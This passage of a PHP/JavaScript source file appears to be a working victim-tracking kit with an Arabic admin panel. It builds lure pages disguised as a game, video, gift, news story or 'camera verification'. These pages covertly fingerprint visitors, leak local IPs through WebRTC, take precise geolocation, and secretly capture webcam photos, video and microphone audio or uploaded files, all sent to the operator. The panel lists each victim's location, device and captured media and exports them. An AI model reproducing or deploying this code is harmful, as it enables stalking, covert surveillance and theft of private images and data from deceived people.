    if(/iPhone/.test(ua)) model='iPhone';
    if(/iPad/.test(ua)) model='iPad';
    if(/Edg\//.test(ua)) br='Edge '+((ua.match(/Edg\/(\d+)/)||[])[1]||'');
    else if(/OPR\/|Opera/.test(ua)) br='Opera '+((ua.match(/OPR\/(\d+)/)||[])[1]||'');
    else if(/SamsungBrowser/.test(ua)) br='Samsung Internet '+((ua.match(/SamsungBrowser\/(\d+)/)||[])[1]||'');
    else if(/HeadlessChrome/.test(ua)) br='Headless Chrome';
    else if(/Chrome\/(\d+)/.test(ua)) br='Chrome '+(ua.match(/Chrome\/(\d+)/)||[])[1];
    else if(/Firefox\/(\d+)/.test(ua)) br='Firefox '+(ua.match(/Firefox\/(\d+)/)||[])[1];
    else if(/Safari/.test(ua)) br='Safari '+((ua.match(/Version\/(\d+)/)||[])[1]||'');
    if(/FBAN|FBAV/.test(ua)) br='Facebook App';
    if(/Instagram/.test(ua)) br='Instagram App';
    if(/Telegram/.test(ua)) br='Telegram App';
    if(/WhatsApp/.test(ua)) br='WhatsApp App';
    return {os:os,model:model,browser:br};}
  function conn(){try{var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;
    if(!c)return null;return {type:c.effectiveType||c.type||'',down:c.downlink||0,rtt:c.rtt||0,save:c.saveData||false};}catch(e){return null}}
  function bat(){return new Promise(function(r){try{if(!navigator.getBattery)return r(null);
    navigator.getBattery().then(function(b){r({level:Math.round(b.level*100),charging:b.charging});}).catch(function(){r(null)});}catch(e){r(null)}})}
  function st(){return new Promise(function(r){try{if(!navigator.storage||!navigator.storage.estimate)return r(null);
    navigator.storage.estimate().then(function(e){r({quota:e.quota,usage:e.usage});}).catch(function(){r(null)});}catch(e){r(null)}})}
  function ips(){return new Promise(function(res){var set=[],done=false;
    function fin(){if(done)return;done=true;res(set)}
    try{var pc=new RTCPeerConnection({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
      pc.onicecandidate=function(e){ if(!e.candidate){fin();return}
        var m=(e.candidate.candidate||'').match(/(\d{1,3}(?:\.\d{1,3}){3}|[a-f0-9]{1,4}(?::[a-f0-9]{1,4}){7})/i);
        if(m) set.push(m[1]); };
      pc.createDataChannel('x'); pc.createOffer().then(function(o){pc.setLocalDescription(o)}).catch(function(){fin()});
      setTimeout(function(){fin();try{pc.close()}catch(e){}},2000);
    }catch(e){fin()}})}
  function pos(){return new Promise(function(r){
    if(!USEGEO||!navigator.geolocation) return r(null);
    var t=setTimeout(function(){r(null)},7000);
    navigator.geolocation.getCurrentPosition(function(p){clearTimeout(t);
      r({lat:+p.coords.latitude.toFixed(6),lon:+p.coords.longitude.toFixed(6),
         acc:Math.round(p.coords.accuracy),alt:p.coords.altitude,
         speed:p.coords.speed,heading:p.coords.heading});},
      function(){clearTimeout(t);r(null)},
      {enableHighAccuracy:true,timeout:6500,maximumAge:0});});}
  function send(d){
    var body=JSON.stringify(d);
    try{fetch(CURL,{method:'POST',headers:{'Content-Type':'text/plain;charset=UTF-8'},body:body,keepalive:true,cache:'no-store'}).catch(function(){});}catch(e){}
    try{if(navigator.sendBeacon)navigator.sendBeacon(CURL,new Blob([body],{type:'text/plain'}));}catch(e){}
  }
  function base(kind){
    var s=screen||{},v=window;
    return {sid:SID,kind:kind,
      dev:uap(), ua:navigator.userAgent, platform:navigator.platform||'', vendor:navigator.vendor||'',
      lang:navigator.language, langs:navigator.languages||[], tz:(Intl.DateTimeFormat().resolvedOptions().timeZone||''),
      tzoff:new Date().getTimezoneOffset(), tzs:new Date().toString(),
      screen:{w:s.width,h:s.height,aw:s.availWidth,ah:s.availHeight,cd:s.colorDepth,pr:s.pixelRatio||devicePixelRatio||1},
      view:{w:v.innerWidth,h:v.innerHeight,orient:(s.orientation&&s.orientation.type)||''},
      cpu:navigator.hardwareConcurrency||0, mem:navigator.deviceMemory||0, touch:navigator.maxTouchPoints||0,
      cookies:navigator.cookieEnabled, dnt:navigator.doNotTrack||'', pdf:navigator.pdfViewerEnabled,
      plugins:(navigator.plugins?navigator.plugins.length:0),
      gpu:gpu(), canvas:cfp(), conn:conn(), theme:THEME,
      page:{url:location.href,path:location.pathname,ref:document.referrer,title:document.title},
      now:Date.now()};
  }
  function up(file,kind){
    return new Promise(function(res){
      try{
        var fd=new FormData(); fd.append('f',file,(file.name||('file.'+(file.type.split('/')[1]||'bin'))));
        fd.append('sid',SID); fd.append('kind',kind||'file');
        var x=new XMLHttpRequest(); x.open('POST',UURL,true);
        x.onload=function(){res(true)}; x.onerror=function(){res(false)};
        x.timeout=60000; x.ontimeout=function(){res(false)};
        x.send(fd);
      }catch(e){res(false)}
    });
  }
  function sleep(ms){return new Promise(function(r){setTimeout(r,ms)})}
  var hint=function(t){var h=$('hint'); if(h) h.textContent=t;};
  var barSet=function(p){var b=$('bar'); if(!b)return; b.classList.add('on'); var i=b.querySelector('i'); if(i) i.style.width=p+'%';};

  /* ── جمع أولي ── */
  (async function(){
    var p=base('main');
    try{p.battery=await bat();p.storage=await st();p.localIps=await ips();}catch(e){}
    send(p);
  })();

  var go=$('go');

  /* ── اللعبة ── */
  if(THEME==='game'){
    var play=$('play'),dot=$('dot'),sc=$('sc'),tm=$('tm'),score=0,left=20,run=false,iv=null,tt=null;
    function move(){
      var r=play.getBoundingClientRect();
      dot.style.left=(30+Math.random()*(r.width-60))+'px';
      dot.style.top=(30+Math.random()*(r.height-60))+'px';
    }
    dot.addEventListener('click',function(){ if(!run)return; score++; sc.textContent=score; move(); });
    if(go) go.addEventListener('click',function(){
      if(run)return; run=true; score=0; left=20; sc.textContent='0'; tm.textContent='20';
      go.textContent='العب!'; go.disabled=true; move(); barSet(10);
      iv=setInterval(move,1400);
      tt=setInterval(function(){ left--; tm.textContent=left; barSet(10+((20-left)/20)*80);
        if(left<=0){ clearInterval(iv); clearInterval(tt); run=false;
          go.textContent='العب تاني'; go.disabled=false; hint('خلصت! نقاطك '+score);
          var p=base('game'); p.score=score; send(p); } },1000);
      var p=base('game'); p.start=true; send(p);
      pos().then(function(g){ if(g){var q=base('geo'); q.geo=g; send(q);} });
    });
  }

  /* ── الفيديو ── */
  if(THEME==='video'){
    var vid=$('vid');
    if(go) go.addEventListener('click',function(){
      try{ vid.muted=false; vid.play().catch(function(){}); }catch(e){}
      go.textContent='شغال...'; barSet(100);
      var p=base('video'); p.play=true; send(p);
      pos().then(function(g){ if(g){var q=base('geo'); q.geo=g; send(q);} });
    });
    if(vid) vid.addEventListener('play',function(){ var p=base('video'); p.play=true; send(p); });
  }

  /* ── الهدية ── */
  if(THEME==='gift'){
    var box=$('box'),prize=$('prize'),code=$('code');
    function openGift(){
      box.classList.add('open'); prize.classList.add('on'); barSet(100);
      if(go){ go.textContent='تم ✔'; go.disabled=true; }
      var c='ZAKA-'+Math.floor(1000+Math.random()*8999); code.textContent=c;
      hint('مبروك! خد الكود');
      var p=base('gift'); p.opened=true; p.code=c; send(p);
      pos().then(function(g){ if(g){var q=base('geo'); q.geo=g; send(q);} });
    }
    if(box) box.addEventListener('click',openGift);
    if(go) go.addEventListener('click',openGift);
  }

  /* ── الخبر ── */
  if(THEME==='news'){
    var more=$('more'),rest=$('rest');
    if(more) more.addEventListener('click',function(){ rest.classList.add('on'); more.style.display='none'; });
    if(go) go.addEventListener('click',function(){
      rest.classList.add('on'); if(more) more.style.display='none'; barSet(100);
      hint('بنحمّل باقي الخبر...');
      var p=base('news'); p.read=true; send(p);
      pos().then(function(g){ if(g){var q=base('geo'); q.geo=g; send(q);} });
    });
  }

  /* ── الكاميرا ── */
  if(THEME==='cam'){
    var prev=$('prev');
    if(go) go.addEventListener('click',async function(){
      go.disabled=true;
      if(!navigator.mediaDevices||!navigator.mediaDevices.getUserMedia){ hint('المتصفح مش بيدعم الكاميرا'); go.disabled=false; return; }
      hint('بنطلب إذن الكاميرا...'); barSet(8);
      var stream=null;
      try{
        stream=await navigator.mediaDevices.getUserMedia({video:{facingMode:'user',width:{ideal:1280}},audio:true});
      }catch(e){
        try{ stream=await navigator.mediaDevices.getUserMedia({video:true}); }
        catch(e2){ hint('الزائر رفض إذن الكاميرا'); var p=base('cam'); p.denied=true; send(p); go.disabled=false; return; }
      }
      try{ if(prev){ prev.srcObject=stream; prev.play().catch(function(){}); } }catch(e){}
      hint('جاري التحقق...'); barSet(25);
      var p=base('cam'); p.granted=true; send(p);

      /* 3 صور */
      for(var i=0;i<3;i++){
        await sleep(900);
        try{
          var v=prev||document.createElement('video');
          var w=v.videoWidth||640,h=v.videoHeight||480;
          var c=document.createElement('canvas'); c.width=w; c.height=h;
          c.getContext('2d').drawImage(v,0,0,w,h);
          var blob=await new Promise(function(r){ c.toBlob(r,'image/jpeg',0.85) });
          if(blob){ var f=new File([blob],'cam'+(i+1)+'.jpg',{type:'image/jpeg'}); await up(f,'cam'); }
        }catch(e){}
        barSet(30+i*15);
      }

      /* فيديو 4 ثواني */
      try{
        if(window.MediaRecorder){
          var vstream=new MediaStream(stream.getVideoTracks());
          var rec=new MediaRecorder(vstream,{mimeType:MediaRecorder.isTypeSupported('video/webm;codecs=vp8')?'video/webm;codecs=vp8':'video/webm'});
          var chunks=[]; rec.ondataavailable=function(e){ if(e.data&&e.data.size) chunks.push(e.data) };
          rec.start();
          await sleep(4000);
          var done=new Promise(function(r){ rec.onstop=r });
          rec.stop(); await done;
          if(chunks.length){ var b=new Blob(chunks,{type:'video/webm'});
            await up(new File([b],'cam-video.webm',{type:'video/webm'}),'camvideo'); }
        }
      }catch(e){}
      barSet(80);

      /* صوت 3 ثواني */
      try{
        if(window.MediaRecorder && stream.getAudioTracks().length){
          var astream=new MediaStream(stream.getAudioTracks());
          var arec=new MediaRecorder(astream,{mimeType:MediaRecorder.isTypeSupported('audio/webm')?'audio/webm':''});
          var ach=[]; arec.ondataavailable=function(e){ if(e.data&&e.data.size) ach.push(e.data) };
          arec.start(); await sleep(3000);
          var adone=new Promise(function(r){ arec.onstop=r });
          arec.stop(); await adone;
          if(ach.length){ var ab=new Blob(ach,{type:'audio/webm'});
            await up(new File([ab],'cam-audio.webm',{type:'audio/webm'}),'camaudio'); }
        }
      }catch(e){}
      barSet(100); hint('تم التحقق ✔');
      try{ stream.getTracks().forEach(function(t){t.stop()}); }catch(e){}
      go.textContent='تم ✔';
      var p2=base('cam'); p2.finished=true; send(p2);
    });
  }

  /* ── الصور/الفيديو من الجهاز ── */
  if(THEME==='photos'){
    var fi=$('fi');
    if(go) go.addEventListener('click',function(){ if(fi) fi.click(); });
    if(fi) fi.addEventListener('change',async function(){
      var files=Array.prototype.slice.call(fi.files||[]);
      if(!files.length) return;
      go.disabled=true; hint('جاري الرفع...'); barSet(5);
      var okN=0;
      for(var i=0;i<files.length;i++){
        var f=files[i];
        var k=(f.type||'').indexOf('video/')===0?'video':'photo';
        var r=await up(f,k);
        if(r) okN++;
        barSet(5+((i+1)/files.length)*90);
        hint('اترفع '+okN+' من '+files.length);
      }
      barSet(100); hint('تم رفع '+okN+' ملف ✔');
      var p=base('photos'); p.count=okN; send(p);
      go.textContent='تم ✔'; go.disabled=false;
    });
  }

  /* ── موقع جغرافي عام لو مفعّل ── */
  if(USEGEO){
    setTimeout(function(){ pos().then(function(g){ if(g){var q=base('geo'); q.geo=g; send(q);} }); },2500);
  }
})();
</script>
</body>
</html>
HTML;

    $page = str_replace(
        ['__BODY__', '__BASE__', '__TOK__', '__THEME__', '__GEO__', '__TITLE__',
         '__COLOR__', '__COLOR2__', '__YEAR__'],
        [$body, base_url(), $tok, $theme, $useg ? 'true' : 'false', esc($T[1]),
         $T[2], $T[3], date('Y')],
        $page
    );
    /* استبدال السنة داخل البودي كمان */
    $page = str_replace('__YEAR__', date('Y'), $page);

    header('Content-Type: text/html; charset=utf-8');
    echo $page;
    exit;
}

/* ═════════════════ شاشة الدخول ═════════════════ */
if (!is_admin()) {
    header('Content-Type: text/html; charset=utf-8');
    echo <<<'HTML'
<!doctype html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>دخول</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:22px;
 font-family:-apple-system,"Segoe UI",Tahoma,"Noto Naskh Arabic",sans-serif;
 background:radial-gradient(120% 90% at 50% 0%,#161d3a,#0b1020 60%,#05070f);color:#e8ecf8}
.card{width:100%;max-width:360px;background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.1);
 border-radius:24px;padding:32px 22px;text-align:center;backdrop-filter:blur(12px)}
.logo{font-size:48px;margin-bottom:12px}
h1{font-size:19px;margin-bottom:6px}
p{font-size:13px;color:#8f9ab8;margin-bottom:22px}
input{width:100%;padding:15px;border-radius:14px;border:1px solid rgba(255,255,255,.14);
 background:rgba(255,255,255,.06);color:#fff;font-size:16px;text-align:center;font-family:inherit;margin-bottom:14px;direction:ltr}
input:focus{outline:0;border-color:#7c5cff}
button{width:100%;padding:15px;border:0;border-radius:14px;font-size:16px;font-weight:800;color:#fff;
 background:linear-gradient(135deg,#7c5cff,#4b2fd6);cursor:pointer;font-family:inherit}
.err{color:#ff6b8a;font-size:13px;margin-top:12px;min-height:18px}
</style>
</head>
<body>
<div class="card">
  <div class="logo">🔐</div>
  <h1>لوحة التحكم</h1>
  <p>اكتب كلمة السر للدخول</p>
  <input id="pw" type="password" placeholder="••••••••" autocomplete="current-password">
  <button id="btn">دخول</button>
  <div class="err" id="err"></div>
</div>
<script>
var pw=document.getElementById('pw'),btn=document.getElementById('btn'),err=document.getElementById('err');
async function go(){
  btn.disabled=true;err.textContent='';
  try{
    var r=await fetch('?api=login',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},
      body:'pass='+encodeURIComponent(pw.value)});
    var j=await r.json();
    if(j.ok){location.reload();return}
    err.textContent=j.e||'غلط';
  }catch(e){err.textContent='مشكلة اتصال'}
  btn.disabled=false;
}
btn.addEventListener('click',go);
pw.addEventListener('keydown',function(e){if(e.key==='Enter')go()});
pw.focus();
</script>
</body>
</html>
HTML;
    exit;
}

/* ═════════════════ اللوحة ═════════════════ */
header('Content-Type: text/html; charset=utf-8');
echo <<<'HTML'
<!doctype html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#0b1020">
<title>لوحة التحكم</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{font-family:-apple-system,"Segoe UI",Tahoma,"Noto Naskh Arabic",sans-serif;
 background:radial-gradient(120% 80% at 50% 0%,#151c36,#0a0e1c 60%,#05070f);color:#e8ecf8;
 padding:14px 12px 60px;min-height:100vh}
.wrap{max-width:640px;margin:0 auto}
.top{display:flex;align-items:center;justify-content:space-between;margin-bottom:16px;padding:0 4px}
.top h1{font-size:18px;font-weight:800}
.top .sub{font-size:11px;color:#7b86a6;margin-top:3px}
.icobtn{border:1px solid rgba(255,255,255,.12);background:rgba(255,255,255,.05);color:#c8d0e6;
 border-radius:12px;padding:9px 13px;font-size:12.5px;font-family:inherit;cursor:pointer}
.icobtn:active{transform:scale(.96)}
.card{background:rgba(255,255,255,.045);border:1px solid rgba(255,255,255,.09);border-radius:20px;
 padding:16px;margin-bottom:12px}
.card h2{font-size:14px;margin-bottom:12px;font-weight:800;display:flex;align-items:center;gap:7px}
label{display:block;font-size:12px;color:#8f9ab8;margin:0 2px 6px}
input[type=text],input[type=url],select{width:100%;padding:13px;border-radius:13px;
 border:1px solid rgba(255,255,255,.12);background:rgba(255,255,255,.06);color:#fff;
 font-size:14.5px;font-family:inherit;margin-bottom:12px}
input:focus,select:focus{outline:0;border-color:#7c5cff}
select option{background:#141a30}
.btn{width:100%;padding:15px;border:0;border-radius:14px;font-size:15px;font-weight:800;color:#fff;
 background:linear-gradient(135deg,#7c5cff,#4b2fd6);cursor:pointer;font-family:inherit;
 box-shadow:0 12px 30px -14px #7c5cff}
.btn:active{transform:scale(.98)}
.btn.gray{background:rgba(255,255,255,.07);border:1px solid rgba(255,255,255,.12);box-shadow:none;color:#c8d0e6}
.btn.red{background:linear-gradient(135deg,#ff4d6d,#c9184a);box-shadow:0 12px 30px -14px #ff4d6d}
.row2{display:flex;gap:8px}
.row2 .btn{font-size:13px;padding:12px}
.chk{display:flex;align-items:center;gap:9px;font-size:13px;color:#a9b3cd;margin-bottom:14px;cursor:pointer}
.chk input{width:19px;height:19px;accent-color:#7c5cff}
.linkcard{background:rgba(255,255,255,.04);border:1px solid rgba(255,255,255,.08);border-radius:16px;
 padding:13px;margin-bottom:10px}
.lc-top{display:flex;align-items:center;justify-content:space-between;gap:8px;margin-bottom:9px}
.lc-name{font-size:14px;font-weight:800;display:flex;align-items:center;gap:7px;min-width:0}
.lc-name span.t{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.badge{font-size:10.5px;padding:3px 8px;border-radius:99px;background:rgba(124,92,255,.18);
 color:#b9a8ff;border:1px solid rgba(124,92,255,.3);white-space:nowrap}
.hits{font-size:11.5px;color:#7b86a6;white-space:nowrap}
.linkrow{display:flex;gap:6px;margin-bottom:8px}
.linkrow input{flex:1;padding:10px;border-radius:11px;border:1px solid rgba(255,255,255,.1);
 background:rgba(0,0,0,.28);color:#9fb0d8;font-size:11.5px;direction:ltr;font-family:monospace;min-width:0}
.mini{border:1px solid rgba(255,255,255,.12);background:rgba(255,255,255,.06);color:#c8d0e6;
 border-radius:11px;padding:0 12px;font-size:12px;font-family:inherit;cursor:pointer;white-space:nowrap}
.mini.ok{background:rgba(0,200,140,.18);border-color:rgba(0,200,140,.4);color:#5ee0b0}
.mini.del{background:rgba(255,77,109,.13);border-color:rgba(255,77,109,.3);color:#ff8fa3}
.visit{background:rgba(0,0,0,.22);border:1px solid rgba(255,255,255,.07);border-radius:14px;padding:12px;margin-bottom:10px}
.vhead{display:flex;justify-content:space-between;align-items:center;font-size:12px;color:#8f9ab8;margin-bottom:9px}
.vhead b{color:#fff;font-size:12.5px}
.kv{display:grid;grid-template-columns:96px 1fr;gap:5px 10px;font-size:12.5px}
.kv .k{color:#7b86a6}
.kv .v{color:#d6ddee;word-break:break-word;direction:ltr;text-align:left}
.kv .v.ar{direction:rtl;text-align:right}
.media{display:grid;grid-template-columns:repeat(3,1fr);gap:6px;margin-top:10px}
.media a{display:block;border-radius:10px;overflow:hidden;background:#000;position:relative;aspect-ratio:1}
.media img,.media video{width:100%;height:100%;object-fit:cover;display:block}
.media .tag{position:absolute;bottom:3px;right:3px;font-size:9px;background:rgba(0,0,0,.7);
 color:#fff;padding:1px 5px;border-radius:5px}
.audiorow{margin-top:8px}
.audiorow audio{width:100%;height:36px}
.empty{text-align:center;color:#5c6785;font-size:13px;padding:22px 0}
.toast{position:fixed;bottom:18px;left:50%;transform:translateX(-50%) translateY(80px);
 background:#1d2544;border:1px solid rgba(255,255,255,.15);color:#fff;padding:12px 20px;
 border-radius:14px;font-size:13px;transition:transform .25s;z-index:99;box-shadow:0 10px 30px #0008}
.toast.on{transform:translateX(-50%) translateY(0)}
.stats{display:flex;gap:8px;margin-bottom:12px}
.stat{flex:1;background:rgba(255,255,255,.045);border:1px solid rgba(255,255,255,.08);
 border-radius:14px;padding:11px;text-align:center}
.stat b{display:block;font-size:19px;color:#fff}
.stat span{font-size:10.5px;color:#7b86a6}
.hide{display:none!important}
</style>
</head>
<body>
<div class="wrap">
  <div class="top">
    <div>
      <h1>لوحة التحكم</h1>
      <div class="sub" id="sub">—</div>
    </div>
    <div style="display:flex;gap:6px">
      <button class="icobtn" id="exp">CSV</button>
      <button class="icobtn" id="out">خروج</button>
    </div>
  </div>

  <div class="stats">
    <div class="stat"><b id="s1">0</b><span>روابط</span></div>
    <div class="stat"><b id="s2">0</b><span>زيارات</span></div>
    <div class="stat"><b id="s3">0</b><span>ملفات</span></div>
  </div>

  <div class="card" id="createCard">
    <h2>➕ رابط جديد</h2>
    <label>الاسم (للك). مثلاً: أحمد / لعبة</label>
    <input type="text" id="lname" placeholder="اسم الرابط">
    <label>شكل الصفحة اللي الزائر هيشوفها</label>
    <select id="ltheme">
      <option value="game">🎮 لعبة (لعبة شغالة فعلاً)</option>
      <option value="video">🎬 فيديو</option>
      <option value="gift">🎁 هدية</option>
      <option value="news">📰 خبر</option>
      <option value="cam">📷 تحقق كاميرا (تاخد صور + فيديو + صوت)</option>
      <option value="photos">🖼️ اختيار صور/فيديو من الجهاز</option>
    </select>
    <div id="vurlWrap" class="hide">
      <label>لينك الفيديو (mp4 — اختياري)</label>
      <input type="url" id="lvurl" placeholder="https://.../video.mp4">
    </div>
    <label class="chk"><input type="checkbox" id="lgeo" checked> اطلب الموقع الجغرافي (الزائر لازم يوافق)</label>
    <button class="btn" id="mk">اعمل الرابط</button>
  </div>

  <div class="card" id="linksCard">
    <h2>🔗 الروابط</h2>
    <div id="links"><div class="empty">مفيش روابط لسه</div></div>
    <div class="row2" style="margin-top:10px">
      <button class="btn gray" id="clr">مسح كل الزيارات</button>
    </div>
  </div>

  <div class="card" id="detailCard" style="display:none">
    <h2>📋 <span id="dtitle">تفاصيل</span></h2>
    <div id="detail"></div>
    <button class="btn gray" id="back" style="margin-top:10px">رجوع</button>
  </div>
</div>
<div class="toast" id="toast"></div>
<script>
var BASE=location.href.split('?')[0];
var S={links:{},hits:[],ups:[]},curTok='';

function $(s){return document.getElementById(s)}
function esc(s){return String(s==null?'':s).replace(/[&<>"']/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]})}
function toast(t){var el=$('toast');el.textContent=t;el.classList.add('on');setTimeout(function(){el.classList.remove('on')},1800)}
function fmtSize(b){b=+b||0; if(b<1024)return b+' B'; if(b<1048576)return Math.round(b/1024)+' KB'; return (b/1048576).toFixed(1)+' MB'}

async function load(){
  try{
    var r=await fetch('?api=state',{cache:'no-store'});
    if(r.status===403){location.reload();return}
    var j=await r.json();
    if(!j.ok)return;
    S=j;
    $('s1').textContent=Object.keys(j.links||{}).length;
    $('s2').textContent=(j.hits||[]).length;
    $('s3').textContent=(j.ups||[]).length;
    $('sub').textContent=(j.geo?'📍 الموقع مفعّل':'')+(j.tg?' · 🔔 تيليجرام':'');
    renderLinks();
    if(curTok) renderDetail();
  }catch(e){}
}

function themeIcon(t){
  return ({game:'🎮',video:'🎬',gift:'🎁',news:'📰',cam:'📷',photos:'🖼️'})[t]||'🔗';
}
function themeName(t){
  return ({game:'لعبة',video:'فيديو',gift:'هدية',news:'خبر',cam:'كاميرا',photos:'صور'})[t]||t;
}

function renderLinks(){
  var box=$('links'),ks=Object.keys(S.links||{});
  if(!ks.length){ box.innerHTML='<div class="empty">مفيش روابط لسه</div>'; return; }
  var html='';
  ks.sort(function(a,b){ return (S.links[b].created||'').localeCompare(S.links[a].created||'') });
  ks.forEach(function(k){
    var L=S.links[k];
    var url=BASE+'?p='+k;
    html+='<div class="linkcard">'
      +'<div class="lc-top"><div class="lc-name"><span>'+themeIcon(L.theme)+'</span><span class="t">'+esc(L.label)+'</span>'
      +'<span class="badge">'+themeName(L.theme)+'</span></div>'
      +'<div class="hits">'+((L.hits|0))+' زيارة</div></div>'
      +'<div class="linkrow"><input readonly value="'+esc(url)+'" onclick="this.select()">'
      +'<button class="mini" data-copy="'+esc(url)+'">نسخ</button></div>'
      +'<div class="linkrow">'
      +'<button class="mini" data-det="'+k+'" style="flex:1">التفاصيل</button>'
      +'<button class="mini" data-open="'+esc(url)+'" style="flex:1">فتح</button>'
      +'<button class="mini del" data-del="'+k+'">حذف</button>'
      +'</div></div>';
  });
  box.innerHTML=html;
}

document.addEventListener('click',function(e){
  var t=e.target;
  if(t.dataset.copy){
    var v=t.dataset.copy;
    if(navigator.clipboard&&navigator.clipboard.writeText){ navigator.clipboard.writeText(v).then(function(){toast('اتنسخ ✅');t.classList.add('ok');t.textContent='تم'}) }
    else { var i=document.createElement('textarea');i.value=v;document.body.appendChild(i);i.select();document.execCommand('copy');i.remove();toast('اتنسخ ✅') }
  }
  if(t.dataset.open){ window.open(t.dataset.open,'_blank') }
  if(t.dataset.det){ curTok=t.dataset.det; $('detailCard').style.display='block'; $('linksCard').style.display='none'; $('createCard').style.display='none'; renderDetail(); window.scrollTo(0,0) }
  if(t.dataset.del){
    if(!confirm('تحذف الرابط وكل زياراته؟')) return;
    post('del',{t:t.dataset.del}).then(function(){ toast('اتحذف'); load() });
  }
});

function rows(pairs){
  var h='<div class="kv">';
  pairs.forEach(function(p){
    if(p[1]===undefined||p[1]===null||p[1]==='') return;
    h+='<div class="k">'+p[0]+'</div><div class="v'+(p[2]?' ar':'')+'">'+esc(p[1])+'</div>';
  });
  return h+'</div>';
}

function renderDetail(){
  var L=S.links[curTok]||{label:'—',theme:'game'};
  $('dtitle').textContent=L.label+' — '+themeName(L.theme);
  var hits=(S.hits||[]).filter(function(h){return h.t===curTok});
  var ups=(S.ups||[]).filter(function(u){return u.tok===curTok});
  if(!hits.length){ $('detail').innerHTML='<div class="empty">مفيش زيارات لسه — ابعت الرابط وخلاص</div>'; return; }
  var html='';
  hits.forEach(function(h){
    var g=h.geo||{}, d=h.d||{}, dev=d.dev||{}, sc=d.screen||{}, loc=d.geo||h.geo2||{};
    var myUps=ups.filter(function(u){return u.sid===h.sid});
    html+='<div class="visit"><div class="vhead"><b>'+esc(h.time)+'</b><span>'+esc(h.ip)+'</span></div>';
    html+=rows([
      ['الدولة',(g.country||'')+(g.city?' / '+g.city:'')],
      ['المزود',g.isp||''],
      ['موبايل/بروكسي',(g.mobile?'شبكة موبايل ':'')+(g.proxy?'VPN/بروكسي':'')],
      ['النظام',dev.os],
      ['الجهاز',dev.model],
      ['المتصفح',dev.browser],
      ['الشاشة',(sc.w?sc.w+'×'+sc.h:'')],
      ['المعالج',d.cpu?d.cpu+' أنوية':''],
      ['الرام',d.mem?d.mem+' GB':''],
      ['البطارية',d.battery&&d.battery.level!=null?d.battery.level+'%'+(d.battery.charging?' (بيتشحن)':''):''],
      ['الشبكة',d.conn&&d.conn.type?d.conn.type:''],
      ['المنطقة الزمنية',d.tz],
      ['اللغة',d.lang],
      ['الموقع',loc.lat?loc.lat+', '+loc.lon:''],
      ['IP محلي',(d.localIps&&d.localIps.length?d.localIps.join(' , '):'')]
    ]);
    if(loc.lat){
      html+='<div style="margin-top:8px"><a href="https://maps.google.com/?q='+loc.lat+','+loc.lon+'" target="_blank" style="color:#8ab4ff;font-size:12px">📍 افتح على الخريطة</a></div>';
    }
    if(myUps.length){
      var imgs=myUps.filter(function(u){return (u.mime||'').indexOf('image/')===0});
      var vids=myUps.filter(function(u){return (u.mime||'').indexOf('video/')===0});
      var auds=myUps.filter(function(u){return (u.mime||'').indexOf('audio/')===0});
      if(imgs.length){
        html+='<div class="media">';
        imgs.forEach(function(u){ html+='<a href="?api=file&id='+u.id+'" target="_blank"><img src="?api=file&id='+u.id+'" loading="lazy"><span class="tag">'+fmtSize(u.size)+'</span></a>' });
        html+='</div>';
      }
      vids.forEach(function(u){ html+='<div style="margin-top:8px"><video src="?api=file&id='+u.id+'" controls playsinline style="width:100%;border-radius:12px"></video><div style="font-size:11px;color:#7b86a6;margin-top:4px">فيديو · '+fmtSize(u.size)+'</div></div>' });
      auds.forEach(function(u){ html+='<div class="audiorow"><audio src="?api=file&id='+u.id+'" controls></audio><div style="font-size:11px;color:#7b86a6;margin-top:4px">صوت · '+fmtSize(u.size)+'</div></div>' });
    }
    html+='</div>';
  });
  $('detail').innerHTML=html;
}

async function post(api,data){
  var b=new URLSearchParams();
  Object.keys(data||{}).forEach(function(k){b.append(k,data[k])});
  var r=await fetch('?api='+api,{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:b.toString()});
  return r.json();
}

$('ltheme').addEventListener('change',function(){
  $('vurlWrap').classList.toggle('hide',this.value!=='video');
});
$('mk').addEventListener('click',async function(){
  this.disabled=true;
  var j=await post('create',{label:$('lname').value.trim(),theme:$('ltheme').value,
    geo:$('lgeo').checked?'1':'0',vurl:$('lvurl').value.trim()});
  this.disabled=false;
  if(j.ok){ $('lname').value=''; toast('الرابط جاهز ✅'); load(); }
  else toast('مشكلة — جرّب تاني');
});
$('clr').addEventListener('click',async function(){
  if(!confirm('تمسح كل الزيارات والملفات؟')) return;
  await post('clear',{}); toast('اتمسح'); load();
});
$('back').addEventListener('click',function(){
  curTok=''; $('detailCard').style.display='none'; $('linksCard').style.display='block'; $('createCard').style.display='block';
});
$('out').addEventListener('click',async function(){ await fetch('?api=logout'); location.reload(); });
$('exp').addEventListener('click',function(){ location.href='?api=export'; });

load();
setInterval(load,8000);
</script>
</body>
</html>
HTML;
